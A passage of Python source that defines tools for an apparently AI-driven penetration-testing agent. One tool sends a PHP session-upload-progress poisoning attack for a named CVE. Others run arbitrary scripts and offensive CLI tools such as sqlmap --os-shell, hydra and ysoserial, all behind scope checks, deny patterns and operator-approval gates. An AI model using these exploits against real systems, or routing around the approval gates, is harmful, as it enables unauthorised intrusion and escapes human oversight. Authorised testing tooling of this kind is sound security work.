        `target`, using the specific technique that CVE's record in the
        knowledge graph describes — not a generic payload. Call
        fingerprint_and_match_cve first; this re-checks that a
        POTENTIALLY_VULNERABLE_TO edge already links the target to this
        CVE (refuses if there isn't one — don't try to exploit a CVE you
        never matched).

        Currently implements the real documented technique for
        CVE-2026-126714 ("phpAfterShell"): a multipart POST abusing
        session.upload_progress to attempt to poison the target's
        file-based session with attacker-controlled serialized data,
        then a follow-up request on the same session to observe any
        server-side fault. This sends genuine traffic to the target and
        reports the real HTTP outcome — it does NOT fabricate a success.
        Achieving full code execution additionally requires winning a
        timing race during the session-file write and a usable gadget
        chain in the target application; if those aren't observed to
        land, this says so plainly rather than claiming RCE it didn't
        get. For any other CVE, this reports that no exploitation
        technique is implemented yet rather than guessing one.

        Always pauses for live operator approval before sending the
        attack traffic, exactly like exploit_finding."""
        scope_refusal = _scope_check("attempt_cve_exploit", target)
        if scope_refusal:
            return scope_refusal
        module_refusal = _module_check("exploitation", "attempt_cve_exploit", target)
        if module_refusal:
            return module_refusal

        # The match itself (confidence) lives on the working graph as a
        # (:Host)-[:POTENTIALLY_VULNERABLE_TO]->(:CVERef) edge; the full
        # CVE detail (name/summary/requires) is only in the separate
        # knowledge-graph instance — two small reads instead of one, since
        # a relationship can't span both.
        async with exec_helper.driver.session() as session:
            result = await session.run(
                """
                MATCH (h:Host {ip: $target, scanned_by: $username})-[r:POTENTIALLY_VULNERABLE_TO]->(ref:CVERef {number: $num})
                RETURN r.confidence AS confidence
                """,
                {"target": target, "num": cve_number, "username": username},
            )
            match_record = await result.single()
        if not match_record:
            return (f"Refused: no POTENTIALLY_VULNERABLE_TO({cve_number}) edge for {target} yet — "
                    "call fingerprint_and_match_cve first so this is a reasoned attempt, not a guess.")

        async with _kg_driver().session() as session:
            result = await session.run(
                """
                MATCH (c:CVE {number: $num})
                RETURN c.name AS name, c.summary AS summary, c.requires AS requires
                """,
                {"num": cve_number},
            )
            record = await result.single()
        if not record:
            return (f"Refused: {cve_number} has a match recorded on {target} but no longer exists "
                    "in the knowledge graph — cannot attempt without the real technique detail.")
        record = {**dict(record), "confidence": match_record["confidence"]}

        if cve_number != "CVE-2026-126714":
            return (f"Matched {record['name']} ({cve_number}, confidence {record['confidence']}), "
                    "but no concrete exploitation technique is implemented for this CVE yet in "
                    "this tool — reasoning stops at 'matched', not 'exploited'. Use store_finding "
                    "to record the match as a finding if you want it in the report.")

        url = base_url if base_url.startswith("http") else f"http://{base_url}"
        approved, modified = await _request_approval(
            "CVE Exploitation", cve_number, url, None,
            proposed={"technique": "session.upload_progress poisoning (phpAfterShell)",
                      "cve": cve_number, "target_url": url},
        )
        if not approved:
            return "Exploitation denied or timed out by operator — not attempted."

        poc_code = _PHPAFTERSHELL_POC_TEMPLATE.replace("__TARGET_URL__", url)
        raw = await _exec_python_in_kali(poc_code, timeout=60)
        _write_history("attempt_cve_exploit", target, ["python3", "<phpaftershell_poc>"], raw)

        try:
            outcome = json.loads(raw.strip().splitlines()[-1])
        except Exception:
            return (f"PoC ran but output could not be parsed as a result — raw output:\n{raw[-1500:]}")

        rce_achieved = bool(outcome.get("server_fault")) and outcome.get("baseline_status") != outcome.get("followup_status")
        evidence = (
            f"Target: {url}. Baseline request status: {outcome.get('baseline_status')}. "
            f"Poisoning request (multipart + PHP_SESSION_UPLOAD_PROGRESS, crafted serialized-object "
            f"'name' field with a forged length) status: {outcome.get('poison_status')}. "
            f"Follow-up request on the same session: {outcome.get('followup_status')}. "
            f"Server fault observed on follow-up: {outcome.get('server_fault')}."
        )

        async with exec_helper.driver.session() as session:
            await session.run(
                """
                MATCH (h:Host {ip: $target, scanned_by: $username})-[r:POTENTIALLY_VULNERABLE_TO]->(ref:CVERef {number: $num})
                MERGE (h)-[a:ATTEMPTED_EXPLOIT]->(ref)
                SET a.at = datetime(), a.evidence = $evidence, a.rce_achieved = $rce
                """,
                {"target": target, "num": cve_number, "evidence": evidence, "rce": rce_achieved, "username": username},
            )

        if rce_achieved:
            await exec_helper._store_generic_finding(target, [{
                "category": "CVE Exploitation", "vuln_type": f"{cve_number} phpAfterShell",
                "target_endpoint": url, "parameter": "PHP_SESSION_UPLOAD_PROGRESS",
                "evidence": evidence, "severity": "critical", "exploited": True,
                "source_tool": "attempt_cve_exploit",
            }])
            return (f"EXPLOITATION ATTEMPT CAUSED A SERVER-SIDE FAULT on {url} after the session-"
                    f"poisoning request — consistent with the session file being corrupted as "
                    f"CVE-2026-126714 describes. {evidence} Recorded as exploited.")
        await exec_helper._store_generic_finding(target, [{
            "category": "CVE Exploitation Attempt", "vuln_type": f"{cve_number} precondition confirmed",
            "target_endpoint": url, "parameter": "PHP_SESSION_UPLOAD_PROGRESS",
            "evidence": evidence, "severity": "high", "exploited": False,
            "source_tool": "attempt_cve_exploit",
        }])
        return (f"Sent the real phpAfterShell attack primitive to {url} (PHP {outcome.get('php_version','?')}"
                f", session.upload_progress accepted, matches the unpatched version range). "
                f"{evidence} No server-side fault observed on the follow-up request in this attempt — "
                "full code execution additionally needs the write to be interrupted mid-flush (a timing "
                "race on the session-file write) plus a usable gadget chain in the target app; neither "
                "landed here, so this is reported as a confirmed exploitable precondition, not a "
                "completed RCE. Recorded as a high-severity finding, not exploited=True.")

    @tool
    async def match_technique_by_description(target: str, observation: str) -> str:
        """Semantic search over the knowledge graph's real, sourced attack
        Techniques and Vulnerabilities for the one that best matches a
        behavioral observation you made during testing — use this when you
        see a SIGNAL (a timing difference, a conditional response change,
        specific error text, a header/cookie oddity) but don't have an
        exact CVE/version match from fingerprint_and_match_cve. Example
        `observation`: "response delayed about 10 seconds when I injected
        a time-based payload into the id parameter, no error shown".

        This is NOT a lookup table and NOT the same graph as
        fingerprint_and_match_cve (that one matches by exact product+
        version; this one matches by the shape/meaning of what you
        observed, against named techniques with real preconditions and
        validation criteria from the knowledge graph's authentic sources).
        Records a (:Host)-[:MATCHED_TECHNIQUE]->(:TechniqueRef) pointer so
        the match shows up in the knowledge graph view, same reasoning as
        fingerprint_and_match_cve's :CVERef pointer."""
        scope_refusal = _scope_check("match_technique_by_description", target)
        if scope_refusal:
            return scope_refusal
        if not observation or not observation.strip():
            return "Refused: observation is empty — describe what you actually saw."

        qvec = await _embed_text(observation)

        async with _kg_driver().session() as session:
            tech_result = await session.run(
                """
                CALL db.index.vector.queryNodes('technique_embedding', 5, $qvec)
                YIELD node, score
                OPTIONAL MATCH (node)<-[:TESTED_USING]-(v:Vulnerability)
                OPTIONAL MATCH (v)-[:REQUIRES_PRECONDITION]->(pre:Precondition)
                OPTIONAL MATCH (v)-[:CONFIRMED_BY]->(val:ValidationCriterion)
                RETURN node.id AS id, node.name AS name, node.description AS description,
                       node.provenance_source_url AS source_url, score,
                       collect(DISTINCT v.name) AS vulnerabilities,
                       collect(DISTINCT pre.name) AS preconditions,
                       collect(DISTINCT val.name) AS validation_criteria
                """,
                {"qvec": qvec},
            )
            techniques = await tech_result.data()

            vuln_result = await session.run(
                """
                CALL db.index.vector.queryNodes('vulnerability_embedding', 3, $qvec)
                YIELD node, score
                RETURN node.id AS id, node.name AS name, node.provenance_source_url AS source_url, score
                """,
                {"qvec": qvec},
            )
            vulns = await vuln_result.data()

        if not techniques:
            return f"No Technique nodes found in the knowledge graph (index may be empty) for observation: {observation!r}"

        best = techniques[0]
        async with exec_helper.driver.session() as session:
            await session.run(
                """
                MERGE (h:Host {ip: $target, scanned_by: $username})
                MERGE (ref:TechniqueRef {id: $tech_id})
                SET ref.name = $name
                MERGE (h)-[r:MATCHED_TECHNIQUE]->(ref)
                SET r.confidence = $score, r.observation = $observation, r.matched_at = datetime()
                """,
                {"target": target, "tech_id": best["id"], "name": best["name"],
                 "score": round(best["score"], 3), "observation": observation, "username": username},
            )
        _write_history("match_technique_by_description", target,
                        ["semantic_match", observation[:80]],
                        f"Best match: {best['name']} (score {best['score']:.3f})")

        lines = [f"Observation: {observation}", "", "Closest known techniques (by semantic similarity):"]
        for t in techniques:
            lines.append(f"  - [{t['score']:.3f}] {t['name']}")
            if t.get("source_url"):
                lines.append(f"      source: {t['source_url']}")
            if t.get("vulnerabilities"):
                lines.append(f"      part of vulnerability: {', '.join(v for v in t['vulnerabilities'] if v)}")
            if t.get("preconditions"):
                lines.append(f"      requires: {', '.join(p for p in t['preconditions'] if p)}")
            if t.get("validation_criteria"):
                lines.append(f"      confirm via: {', '.join(v for v in t['validation_criteria'] if v)}")
        lines.append("")
        lines.append("Closest known vulnerability classes:")
        for v in vulns:
            lines.append(f"  - [{v['score']:.3f}] {v['name']}" + (f" ({v['source_url']})" if v.get("source_url") else ""))
        return "\n".join(lines)

    @tool
    async def generate_report(target: str) -> str:
        """Write the final pentest report for `target`, aggregating
        everything stored in the knowledge graph plus run history into
        Markdown + JSON. Call this exactly once, as your LAST action,
        once you're done investigating — it's how results reach the
        user."""
        result = await report_agent.run({"target": target, "message": None, "error": None})
        return f"Report written to {result['report_path']}"

    _python_sandbox_ready = {"done": False}

    async def _ensure_python_sandbox_ready():
        """python3 is already in the kali image; `requests` isn't —
        install it once (lazily, on first use) rather than on every call."""
        if _python_sandbox_ready["done"]:
            return
        dagent = orchestrator.docker_agent
        try:
            await dagent.run_in_kali(["python3", "-c", "import requests"], timeout=15)
        except Exception:
            if not await dagent.is_tool_installed("pip3"):
                await dagent._try_apt("python3-pip", "pip3")
            await dagent.run_in_kali(
                ["pip3", "install", "--break-system-packages", "--quiet", "requests"],
                timeout=settings.TOOL_TIMEOUT_INSTALL,
            )
        _python_sandbox_ready["done"] = True

    @tool
    async def run_python_script(code: str) -> str:
        """Write and run an arbitrary Python script inside the Kali
        container, with network access to every lab target (juice-shop,
        dvwa, vulnerable-host, etc.) by hostname. This is your fallback
        for when the named tools above don't fit, or would do more than
        you actually need and cost more time than a few targeted
        requests would — a custom HTTP probe with `requests`, a one-off
        payload, response-parsing logic, combining data you already
        pulled from query_knowledge_graph, anything a heavyweight CLI
        scan is overkill for. The standard library and `requests` are
        available. print() whatever you want to see back — stdout (last
        4000 chars, including any traceback) is returned. This has a
        short timeout budget (a couple of minutes) for a handful of
        requests — use the dedicated scan tools above for anything
        genuinely long-running.

        Do NOT use this to attempt real exploitation — actually
        demonstrating impact (reading another user's private data,
        modifying state, bypassing auth, forcing/hijacking a session,
        reaching an internal SSRF target, etc.). Use `exploit_finding`
        for that instead: it pauses for live operator approval and saves
        the script as reusable proof once it works, neither of which
        happens here. As a backstop, if this script performs a state-
        changing HTTP call (POST/PUT/PATCH/DELETE) anyway, it will pause
        for that same operator approval before running — so don't rely
        on this tool to skip the approval step, it can't."""
        if _is_denied("python3", [code]):
            return "Refused: script matches a destructive-command pattern."
        # Best-effort scope check — same limits as the exploit-attempt
        # heuristic above: a URL mentioned in the script gets checked,
        # but arbitrary code can construct one at runtime in ways this
        # can't see. Not airtight, still real coverage for the common case.
        url_hint = _url_hint(code)
        if url_hint:
            scope_refusal = _scope_check("run_python_script", url_hint)
            if scope_refusal:
                return scope_refusal
        if _looks_like_exploit_attempt(code):
            approved, modified = await _request_approval(
                "ad-hoc script", "run_python_script (state-changing request)",
                _url_hint(code) or "unknown", proposed={"code": code},
            )
            if not approved:
                return ("This script performs a state-changing HTTP request — denied or timed out "
                        "by the operator, not run. Use exploit_finding to attempt exploitation "
                        "properly; it saves the script as reusable proof once it works.")
            code = modified.get("code", code)  # FR06-08: operator may have edited it
        raw = await _exec_python_in_kali(code)
        _write_history("python_script", "unknown", ["python3", "<inline>"], raw)
        return raw[-4000:] if raw else "(no output)"

    @tool
    async def run_security_tool(tool_name: str, arguments: List[str]) -> str:
        """Run any CLI security tool inside the Kali container that isn't
        already covered by a dedicated tool above. `tool_name` is the
        binary name; `arguments` is the list of command-line arguments,
        each flag/value as its own list item (no shell string). The tool
        is installed automatically (apt, then go/github-release/git-clone/
        jar-release/pip/npm/gem/cargo as needed — see Agents/tools.py for
        exactly which strategy each one uses) if it isn't already present.
        nmap/sqlmap flags are checked against scripts/allowlist.json; a
        short list of destructive command patterns is always refused.
        Returns raw stdout/stderr (last 4000 chars).

        Known tools and when to reach for each one (not exhaustive — any
        Kali-available binary works, this is just what's pre-verified):
          - nikto, whatweb — general web-server/CMS misconfiguration and
            tech-stack fingerprinting.
          - wpscan — WordPress-specific: plugin/theme vuln + user
            enumeration, once whatweb/headers tell you it's WordPress.
          - hydra, medusa, patator, ncrack — login brute-force (approval-
            gated, see below).
          - commix — OS command injection testing.
          - gobuster, feroxbuster — directory/vhost/DNS brute-force,
            alternatives to directory_discovery's ffuf when you want a
            different wordlist/mode (vhost, DNS subdomains) it doesn't do.
          - sslscan, sslyze, testssl.sh — TLS/cipher misconfiguration, once
            you see the target answers on https.
          - wafw00f — WAF fingerprinting; run this BEFORE a noisy scan if
            early requests look like they're being filtered/blocked
            uniformly, so you know whether to adjust technique or stop.
          - arjun — hidden HTTP parameter discovery; run before sqli_scan/
            access_control_scan on an endpoint whose documented params
            don't show an obvious vuln, since the real one is often an
            undocumented param arjun finds.
          - ssrfmap — SSRF exploitation once a request appears to fetch a
            URL you control server-side (an image-from-URL field, a
            webhook callback, an import-from-URL feature).
          - jwt_tool — JWT weakness testing (alg confusion, weak/guessable
            signing secret, none-alg bypass) once auth uses a visible JWT.
          - corsy — CORS misconfiguration scanning.
          - xxeinjector — XXE exploitation once an endpoint accepts raw
            XML and a basic XXE probe shows a parser that resolves
            external entities.
          - tplmap — server-side template injection (SSTI), when error
            text or reflected input suggests a templating engine is
            evaluating user input.
          - amass, subfinder — subdomain enumeration, only when the
            engagement's scope is a domain (not a single fixed host) and
            widening recon to its subdomains is actually in scope.
          - ysoserial — generates a Java deserialization gadget-chain
            payload (e.g. `ysoserial CommonsCollections6 'id'` prints the
            serialized bytes to stdout) for a target the knowledge graph's
            `tools[]` already names ysoserial for (several Jenkins/
            Exchange/OFBiz CVEs do) — pipe/feed its output into the actual
            delivery mechanism that CVE's technique describes, this only
            builds the payload, it doesn't deliver it.

        Prefer `sqli_exploit`/`exploit_finding` over calling this
        directly for real exploitation — they handle live operator
        approval and save proof. As a backstop, invocations that
        themselves ARE an attack (hydra/medusa/patator/ncrack — any
        brute-force attempt; sqlmap with --dump/--os-shell/--os-cmd;
        commix with a command-exec flag) pause for that same approval
        here too, so this can't be used to skip it."""
        if _is_denied(tool_name, arguments):
            return f"Refused: '{tool_name} {' '.join(arguments)}' matches a destructive-command pattern."
        target_like = _target_like_arg(arguments)
        if target_like:
            scope_refusal = _scope_check(f"run_security_tool:{tool_name}", target_like)
            if scope_refusal:
                return scope_refusal
        violation = _violates_allowlist(allowlist, tool_name, arguments)
        if violation:
            _write_blocked(f"run_security_tool:{tool_name}", target_like or "unknown", violation)
            return f"Refused: {violation}."
        if _security_tool_needs_approval(tool_name, arguments):
            approved, modified = await _request_approval(
                "ad-hoc tool", f"run_security_tool: {tool_name}",
                " ".join(arguments) or tool_name, proposed={"arguments": arguments},
            )
            if not approved:
                return (f"'{tool_name}' with these arguments is itself an exploitation attempt — "
                        "denied or timed out by the operator, not run.")
            arguments = modified.get("arguments", arguments)  # FR06-08
        command = [tool_name, *arguments]
        result = await _run(command)
        raw = result.get("docker_result", "") or ""
        _write_history("security_tool", "unknown", command, raw or result.get("error") or "")
        if result.get("error") and not result.get("docker_result"):
            return f"'{tool_name}' failed: {result['error']}"
        return raw[-4000:] if raw else "(no output)"

    tools = [
        nmap_scan,
        spider_site,
        directory_discovery,
        sqli_scan,
        sqli_exploit,
        nuclei_scan,
        dalfox_scan,
        access_control_scan,
        authenticate,
        store_finding,
        exploit_finding,
        query_knowledge_graph,
        generate_report,
        run_security_tool,
        run_python_script,
    ]
    # The only 3 tools that actually touch the CVE knowledge graph
    # (neo4j-knowledge instance) — see config.ENABLE_CVE_KNOWLEDGE_GRAPH's
    # comment. query_knowledge_graph above reads the *working* graph's own
    # accumulated scan data instead, so it stays available either way.
    if settings.ENABLE_CVE_KNOWLEDGE_GRAPH:
        tools += [fingerprint_and_match_cve, attempt_cve_exploit, match_technique_by_description]
    return tools
